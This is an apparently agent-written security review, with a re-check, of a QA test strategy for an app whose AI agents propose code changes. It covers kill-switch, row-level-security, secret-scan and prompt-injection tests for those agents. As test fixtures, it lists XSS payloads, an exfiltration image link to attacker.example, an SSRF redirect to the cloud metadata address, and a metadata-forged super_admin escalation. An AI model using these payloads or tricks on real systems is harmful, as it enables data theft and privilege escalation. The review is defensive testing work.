# Security review of the QA test strategy, by Vera (security-engineer), Round C, 2026-12-10

Saved verbatim by the main session (acting as orchestrator) from the reviewer's returned text.

# Security review: QA test strategy (Step 10, Round C)

**Reviewer:** Vera (security engineer), 2026-12-10. I am Quinn's assigned reviewer (`docs/collaboration-matrix.md` line 35: Quinn reviewed by Vera). Quinn does not review me, and I did not write any of this.

**Verdict: REVISE.** There are 4 blocking findings, 8 major and 5 minor. In its current form the strategy cannot be the test basis for step 12B, and I will not give security sign-off against it. The fault is not the intent: the principles in §1 and the honest-reporting classes in §9 are sound. The trouble is that the security section (§4.8, 8 rows) is much thinner than the binding decisions it has to implement. In places its negative controls cannot go red, or the tests cannot detect the failure they exist to catch.

## Scope
- **Read in full:** `docs/qa/test-strategy.md`. Skimmed `docs/qa/accessibility-requirements.md`.
- **Checked against:**
  - my `docs/security/threat-model-2026-12-10.md` and `docs/security/kill-switch-decision-2026-12-10.md`
  - ADR-0008, ADR-0012, ADR-0015, ADR-0016, ADR-0017
  - `security-architecture.md` T1–T14 and §5 (allow-list)
  - `research-governance.md` §7
  - Quinn's `knowledge/qa-accessibility-engineer/methods/01-honest-test-reporting.md` and `examples/01-test-report-formatter.mjs`
- **Out of scope:** science tests S1–S15 (the methodology auditor's), usability method, WCAG thresholds.
- I found no prompt-injection content in the reviewed files.

## Tests run
Nothing exists to test (design only). I ran two things:

1. **Term count** in the strategy (`grep -c` per term).
   - Zero hits: `ADR-0012`, `ADR-0015`, `threat-model`, `kill-switch-decision`, `sk-ant`, `github_pat`, `eyJ`, `editor`, `user_metadata`, `Realtime`, `audit_log`, `ruleset`, `permissions`, `SSRF`, `AGENTS_ENABLED`, `package.json`, `lockfile`, `sw.js`, `symlink`, `100644`.
   - `researcher` appears 5 times.
2. **Formatter probe** (synthetic input, not a test of the app): `node /tmp/claude-0/s/460722740887/scratchpad/probe_formatter.mjs`, which imports Quinn's `buildReport`. Output:
   - `A unit check: met (live) | gate: true | mocked count: 2`. When every security test is `[mock]` and one unrelated live test shares the check, the gate passes.
   - `B unlabelled stub classified as: live`. A test that stubs `getUser` without a marker counts as live.
   - `C e2e check: NOT MET (mocked only) | gate: false`. e2e runs that use substituted network responses, labelled `[mock]` as §4.3 requires, fail the gate permanently.

## Findings

### Blocking

**B1. The security integration tests are not a merge gate** (§8, §2 L3)
- **Problem:** §8 lists L1, L2, L4, L5, L6, L8, L9 (allow-list and bundle scan only), L10, citations and the report step. **L3 integration is missing.** These tests live in L3 and so gate nothing:
  - the 401/403 role matrix
  - the whole kill-switch matrix (decision §7 T2–T6, T9)
  - double approval
  - the `diff_sha256` 409
  - the ADR-0015 HMAC token tests
- **Evidence:** the `supabase-auth` skill quality bar (a non-admin gets 403 on every admin route); the `automated-testing` skill step 2 ("security-critical tests always exist"); threat model §5. Without a gate, a PR that deletes the role check in `_lib/auth.ts` merges green.
- **Fix:**
  - Add "Integration tests (L3), including all L9 security tests" as a required check, and name it in the ADR-0008 amendment (D5).
  - Add the static kill-switch coverage test (decision T7) to the required unit check.

**B2. Kill-switch tests are incomplete and invert the binding semantics** (§4.8 row 3)
- **Problems:**
  - "Kill switch off: function returns disabled before authentication" reverses the binding terminology. In the decision and ADR-0012, switch OFF means agents allowed, and the pre-auth body is `{"error":"unavailable"}`, not `disabled` (`disabled` is the post-auth database-flag response).
  - Ambiguity about on/off in a security test spec is how fail-open code ships.
  - The listed negative control, "flip env in fixture; expect behaviour change", is the test itself, not removal of the control.
  - None of decision §7 T1–T10 is carried over.
  - Neither ADR-0012 nor ADR-0015 is cited.
- **Fix:** import T1–T10 verbatim, using the decision's on/off terms:
  1. T1: exact-match parse (`undefined`, `""`, `TRUE`, `" true"`, `"true\n"`, `1`, a throwing getter).
  2. T2: the full matrix, including zero Auth, database, Anthropic and GitHub spy calls when the environment is not exactly `true`, and a byte-identical `503` across callers.
  3. T3: exempt endpoint.
  4. T4: stop at checkpoint.
  5. T5: retry with no `attempts` increment.
  6. T6: dispatcher, with no automatic resume (ADR-0015 `agents_resumed_at`).
  7. T7: static coverage. `exempt` must equal `{admin-kill-switch}`, and the first statement is the guard.
  8. T8: egress wrappers make 0 fetches.
  9. T9: PR background stops before ref and before PR.
  10. T10: `AGENTS_ENABLED` absent from `src/` and the bundle.
  11. Both switches must agree: the database flag cannot re-enable what the environment stopped, and vice versa.
  12. No `audit_log` row for requests rejected at step 1 or 2.

  Real negative controls (mutants):
  - move the guard after `getUser` → T2 red
  - change exact match to a truthy parse → T1 red
  - delete the wrapper check → T8 red
  - drop one function's scope declaration → T7 red

**B3. The RLS negative control cannot fail the tests that matter** (§4.2, §4.8 row 2)
- **Problem:** "Disables one policy" / "drop the RLS policy; expect red" is ineffective. With RLS enabled, dropping a policy leaves the table deny-all, so every **denial** test stays green; only the "allowed" tests go red. The control you need to prove is the denial. The suite also covers only tables it already knows about, so a new table created without RLS is invisible to it.
- **Evidence:** T1 and the RLS controls in `security-architecture.md`; data-architecture §5; the secure-development rule "RLS on every exposed table", deny-by-default.
- **Fix:**
  - Mutants: `ALTER TABLE … DISABLE ROW LEVEL SECURITY`, replace a policy with `USING (true)`, and `GRANT` to `authenticated`. Each must turn a denial test red.
  - Add a catalog test that fails if any table in an exposed schema has `rowsecurity = false`.
  - Add a catalog test that fails if any view there is not `security_invoker`.
  - Add a catalog test that fails if any `security definer` function lacks a fixed `search_path` (TM-A2).

**B4. The bundle secret scan cannot detect the real leak path** (§4.8 row 7; ADR-0008 required check)
- **Problems:**
  - It greps for **names** (`ANTHROPIC_API_KEY`, `GITHUB_TOKEN`), not value prefixes. A leaked Anthropic key is `sk-ant-…` and never contains its variable name. The threat model, T2 and the skill all specify `sb_secret_`, `sk-ant-`, `github_pat_` and `eyJ` (legacy JWT keys).
  - More fundamentally, **CI builds without secrets**, so a bundler-prefixed secret variable is inlined only in the Netlify production build. The CI scan is green by construction for TM-K1.
  - Planting a fake token only shows that grep works, not that the leak path is covered.
- **Fix:**
  1. Value-prefix scan over all of `dist/`, including `.map` files, `sw.js` and HTML.
  2. A static test that front-end source references only allow-listed public variables (Supabase URL and publishable key) and never `AGENTS_ENABLED` or `INVOCATION_HMAC_KEY`. The HMAC key has no prefix, so only a name check can catch it.
  3. Negative control through the real mechanism: set a fake `sb_secret_FAKE…` in a bundler-prefixed variable in a CI fixture build and reference it → red.
  4. The same value-prefix scan as a post-build step in the Netlify production build, which is the only build that holds the values.
  5. Scanners report only file, line and pattern id, **never the match**, because CI logs are public.

### Major

**M1. The prompt-injection test is tautological and has no negative control** (§4.8 row 6)
- **Problem:** with recorded Claude responses, "not followed" is fixed by the recording, so the test proves nothing.
- **Fix:** split it in two.
  - **(a) Deterministic harness tests, live for the property:**
    - The reader tool list excludes `propose_change`. Negative control: grant it in a fixture → red.
    - A recorded malicious `tool_use` of `propose_change` from a reader turn is rejected by the server.
    - Fetched text is wrapped in a delimited block with URL and hash.
    - The summary schema rejects instruction-bearing or over-length free text (TM-P2).
    - Every prompt under `src/agents/prompts/**` still contains the untrusted-data clause (TM-P6).
    - A recorded `refusal` sends the job to `waiting_review` with no retry on another model (TM-P7, current rule while decision F is open).
  - **(b) A live-model adversarial set**, run at 12B and on every prompt change. Report model id, date, number of cases and counts. It is never inferred from mocks.
- **Conflict to surface:** T4(g) says "run in CI", but CI has no secrets. See owner decision 1.

**M2. The allow-list cases cover about a third of §5** (§4.8 row 4)
- **Missing deny cases:**
  - `netlify/**` as a whole (not only "auth functions"), `supabase/**` as a whole, `pipeline/**`
  - `package.json`, lockfiles (supply chain), `public/sw.js`, `**/*.env*`, `**/.npmrc`
  - absolute paths, more than 20 files
  - modes `100755`, `120000` (symlink) and `160000` (submodule)
- **Missing deny-by-default cases** for unlisted paths: `scripts/verify_citations.py`, `.claude/hooks/agent_guard.py`, `CLAUDE.md`, `docs/roster/roster.json`, `CODEOWNERS`.
- **Missing canonicalisation cases:** `%2e%2e`, backslashes, `./`, case variants such as `.GitHub/`, trailing slash, NUL, duplicate paths in one proposal, and modifying an existing `tests/e2e` file ("new tests only").
- **Missing deny-wins case:** `docs/research/x.env.md`.
- **Fix:** add all of the above, and test all three enforcement points:
  - creation
  - approval: insert a row that bypassed the creation check through a service-role fixture, and approval must refuse it
  - CI `allowlist-check`: a test PR that edits the allow-list file **and** a denied path must still fail, proving the base-branch copy is what runs

**M3. The role set contradicts ADR-0017 and misses the main escalation path** (§2 L4, §4.2, §4.8 rows 1–2)
- **Problems:**
  - Tests use `researcher`, which ADR-0017 says is not created. `editor`, `viewer` and an unknown role string are absent.
  - Row 1 targets "`/agents`" (a UI page; hiding is cosmetic) and omits `GET`/`POST /api/admin/kill-switch`.
  - There is no test that a user who sets their own `user_metadata.role = 'super_admin'` with `auth.updateUser`, with no `user_roles` row, still gets 403. That is the T1 failure mode named in both skills.
- **Fix:**
  - Use the ADR-0017 route table, with callers {anonymous, malformed, expired, wrong-project token, metadata-forged, viewer, editor, unknown role, `super_admin`} against every function endpoint.
  - pgTAP: non-admin writes to `user_roles` (insert and update own row), `app_settings` (flipping the database kill flag) and the admin RPCs (`admin_stop_agents`, `admin_resume_agents`, role grant) are all denied.

**M4. "Other users' data" is one clause** (§4.8 row 2)
- **Fix:**
  - Two-user tests: A against B's rows for select, update and delete, plus insert with `user_id = B` (`WITH CHECK`).
  - A Realtime subscription as a viewer on `agent_jobs` receives nothing (TM-A5, unverified platform behaviour, so it must be tested).
  - Workspace tables, once they exist.

**M5. Renderer, XSS and exfiltration are untested, and previews are off**
- **Problem:** nothing covers T12 or TM-P3. Threat model §4.6: because Deploy Previews are off, agent content first renders in production, so renderer safety must be proven by CI e2e.
- **Fix:** Playwright with agent-output fixtures containing `<script>`, `<img onerror>`, `![x](https://attacker.example/?d=…)` and `javascript:` links. Assert:
  - zero requests to non-allow-listed hosts (request listener)
  - no script execution
  - links carry `rel="noopener noreferrer"`
  - the CSP header is present with the expected `img-src`

  Also assert function response headers (`Cache-Control: no-store`, `nosniff`, JSON) per decision §4.

**M6. CI integrity controls from threat-model §4.5 are missing**
- **Missing:** a workflow lint that:
  - fails if any workflow lacks top-level `permissions: contents: read`
  - fails if any workflow uses `pull_request_target`
  - fails if any PR-triggered job references `secrets.*`

  This matters because `tests/e2e/**` is agent-writable and runs in CI (B6).
- **Also needed:**
  - The report formatter (§8 item 11) and the Playwright config live on denied paths and run from the base branch, as `allowlist-check` does. Otherwise the gate's own judge is editable.
  - A repository and diff secret scan (TM-K2), plus secret scans of proposal content and the PR body (ADR-0016). Today item 9 has the bundle scan only.
- **§8 must state its dependencies:**
  - Without decision D (a `main` ruleset), every item is advisory (TM-F1).
  - Whether PAT-opened PRs trigger `pull_request` workflows is unverified; the first agent PR must record it.

**M7. Mock classification undermines honest security reporting** (§9, §4.3, formatter)
- **Problems (shown by the probe):**
  - **(A)** The gate is per check, not per control, so a security control with only mocked coverage is hidden by any live test in the same check.
  - **(B)** Classification relies on self-labelling, so an unmarked stub counts as live.
  - **(C)** §4.3 labels all fixture-network e2e as `[mock]`, which makes the required e2e check permanently "NOT MET". That invites relabelling to get green.
  - Many security assertions, such as "zero Anthropic calls" with a spy, are fully live for the property under test even though a dependency is replaced. The current two classes cannot express that.
- **Fix:**
  - Classify each test by what the claim depends on. A substituted dependency whose behaviour is not the claim is labelled live, with the substituted dependency listed. A claim that depends on mocked behaviour is labelled mocked.
  - Add a per-control coverage table: each T or TM item has ≥1 live test, or is listed as "mocked-only / not run". I treat that listing as not met for security sign-off.
  - Add a lint that requires a mock marker on any test using `page.route`, fetch spies, msw or stubbed `getUser`.

**M8. Approval-flow tests lack concurrency and complete negative controls** (§4.8 row 5)
- **Problems:** double approval must be tested with **parallel** requests on two real Postgres connections (exactly one row updated, one worker invocation), not sequential ones. The single negative control in row 5 covers only `diff_sha256`.
- **Missing from ADR-0016:**
  - hash stability across key order
  - stale hash returns `409` with nothing invoked
  - `UPDATE files` raises, even for the service role
  - the worker recompute mismatch fails the proposal
  - the PR body holds no fetched text
- **Missing from github-pr-flow:**
  - a `base_tree` mutant (remove it → recorded-sequence test red)
  - `422` on create-ref stops
  - a static test that no ref update sends `force: true`
- **Missing from the threat model:**
  - the TM-J4 parallel limit race
  - the TM-J2 Anthropic `400` at the cap is not retried
  - the SSRF suite for the fetch tool (TM-P4: private, loopback and link-local IPs, a redirect to `169.254.169.254`, non-HTTPS, size caps, against a local fixture server)
  - `audit_log` has no UPDATE or DELETE for any role, plus the hash-chain verifier (T9)

### Minor
- **m1.** The "Binding sources" header omits ADR-0012, ADR-0015, ADR-0016, ADR-0017 and both of my `docs/security/` files. Add them.
- **m2.** §9 should state that QA's "sign" verdict does not cover security. Release needs my separate sign-off (`research-governance.md` §7).
- **m3.** Owner-evidence checks belong in the release checklist as "manual, owner evidence":
  - no Netlify preview check on a new PR, and branch deploys set to production only (TM-F2)
  - ruleset export (D)
  - step-13 manual kill-switch checks (a)–(d)
- **m4.** Accessibility requirements, security side:
  - A11Y-45 "preserves entered work" must not persist authenticated content in the SW cache or `localStorage`.
  - Session extension must not exceed the server-side session policy.
  - A11Y-39 job-status live regions must render model text as text, not HTML (T12).
  - A11Y-49 aligns with re-auth/MFA for turning flags on (paste allowed). Good.
- **m5.** §4.8 says the negative controls run "in a fixture build" but never says where or when. Specify a mutation job: per PR touching `netlify/functions/_lib/**`, `supabase/**` or the allow-list, and nightly on `main`. Report its results as their own class.

## Residual risks (after the fixes)
- Mocked GitHub sequences do not prove GitHub's real behaviour. One live throwaway `agent/test-*` PR at 12B remains necessary.
- A live adversarial set samples injection; it does not prove resistance.
- Platform behaviours (Realtime and RLS, PAT-triggered workflows, rollback snapshots) stay unverified until tested.
- All CI gates are advisory until decision D is enabled.

## Sign-off
Not given. **Block on B1–B4** for acceptance as the 12B test basis. M1–M8 must be resolved or explicitly accepted by the owner before I can sign off at release. I will re-review once the strategy is revised.

---

1. **Summary:** Quinn's principles and reporting classes are sound, but the security section is thin. Integration-level security tests are not gated, the kill-switch tests invert ADR-0012's terms and omit T1–T10, the RLS mutation cannot fail denial tests, and the bundle scan cannot see the real leak path. My verdict is revise, with 4 blocking, 8 major and 5 minor findings.
2. **Uncertainty and limits:**
   - Design-only review; no app tests exist or ran.
   - The formatter probe used synthetic input against Quinn's example code, not a CI system.
   - Supabase behaviours were not re-verified, since I have no web access: that users can write their own `user_metadata` through `auth.updateUser`, and that views bypass RLS unless they use `security_invoker`. Verify both against current Supabase docs before writing the tests.
   - Science and usability sections were not reviewed.
3. **Files changed:** none in the repo. One probe script in the scratchpad: `/tmp/claude-0/s/460722740887/scratchpad/probe_formatter.mjs`.
4. **Needs review by:** the project owner (my reviewer).
5. **Decisions for the owner:**
   1. **Live adversarial runs (M1):** run them locally by the owner with recorded results, or in a manually triggered Actions workflow that uses an environment-protected Anthropic key on `main` only. The second option introduces a secret into Actions and needs a security review.
   2. **Decision D:** enable the `main` ruleset. Every CI gate in §8 is advisory without it.
   3. **Mutation job:** whether the negative-control job (m5) runs per relevant PR or nightly only, which is a credit and minutes trade-off.

---

## Re-check (revision 1), Vera, 2026-12-10

**Scope:** only B1–B4, plus whether each of M1–M8 is either resolved or explicitly left open for the owner. Read: `docs/qa/test-strategy.md` §2, §4.2, §4.3, §4.8 (4.8.1–4.8.11), §8, §9, §10, §11 and §12 (revision record), and `docs/qa/accessibility-requirements.md` rows A11Y-39, A11Y-45 and A11Y-49. Commands: `grep -n` for role names, header ADRs, scan patterns and the A11Y rows. No app tests exist and none ran. I found no prompt-injection content.

| Item | Status | Where |
|---|---|---|
| B1 | **Resolved.** L3 integration, including all L9 security tests, is required check 5; T1, T7 and T8, the front-end env allow-list test and the workflow and mock-marker lints are in required check 2; named in D5 | §8 items 2 and 5, §11 D5 |
| B2 | **Resolved.** T1–T10 imported with ADR-0012 on/off terms and both bodies (`unavailable` before auth, `disabled` after); both switches must agree; no audit row at steps 1 and 2; headers checked; ADR-0015 token tests added; real mutants | §4.8.3 |
| B3 | **Resolved.** Mutants: disable RLS, `USING (true)`, `GRANT`, a non-invoker view, a table with RLS off, a definer function without `search_path`; three catalog tests plus `audit_log` immutability | §4.2 |
| B4 | **Resolved.** Value-prefix scan over all of `dist/`, including maps, `sw.js` and HTML; front-end env allow-list; a negative control through the real bundler mechanism; the same scan in the Netlify production build; the scanner never prints the match | §4.8.8, §8 item 10 |
| M1 | Resolved (a); (b) left open as **D7** | §4.8.6 |
| M2–M6, M8 | Resolved | §4.8.2, §4.8.4, §4.8.5, §4.8.7, §4.8.9, §4.8.10, §4.2 |
| M7 | Resolved in the strategy; formatter change routed, and until it lands the formatter's output is not used for sign-off | §9.2 |
| Ruleset | Left open as **D8**; every gate is advisory until it is decided | §8, §11 |
| Mutation cadence | Left open as **D9**; the job is "not run" and not required until decided | §4.8.1 |

**Verdict: block cleared.** The strategy is accepted as the security test basis for 12B. This is **not** release sign-off.

**Residual items:**
1. Every mutant, including the B2–B4 negative controls, runs only in the mutation job. That job is not required, and its cadence (D9) is open, so until the owner decides, none of the controls is shown to go red. §4.8.8 does not say which job runs the bundler fake-secret control; place it in the mutation job or in required check 10.
2. Release sign-off still depends on:
   - D7 and D8 being decided
   - the formatter change
   - the `.github/` and `netlify.toml` hand-offs (workflow lint wiring, post-build scan, base-branch judge)
   - one live throwaway `agent/test-*` PR
   - the Supabase platform behaviours listed in §10 being verified from current docs
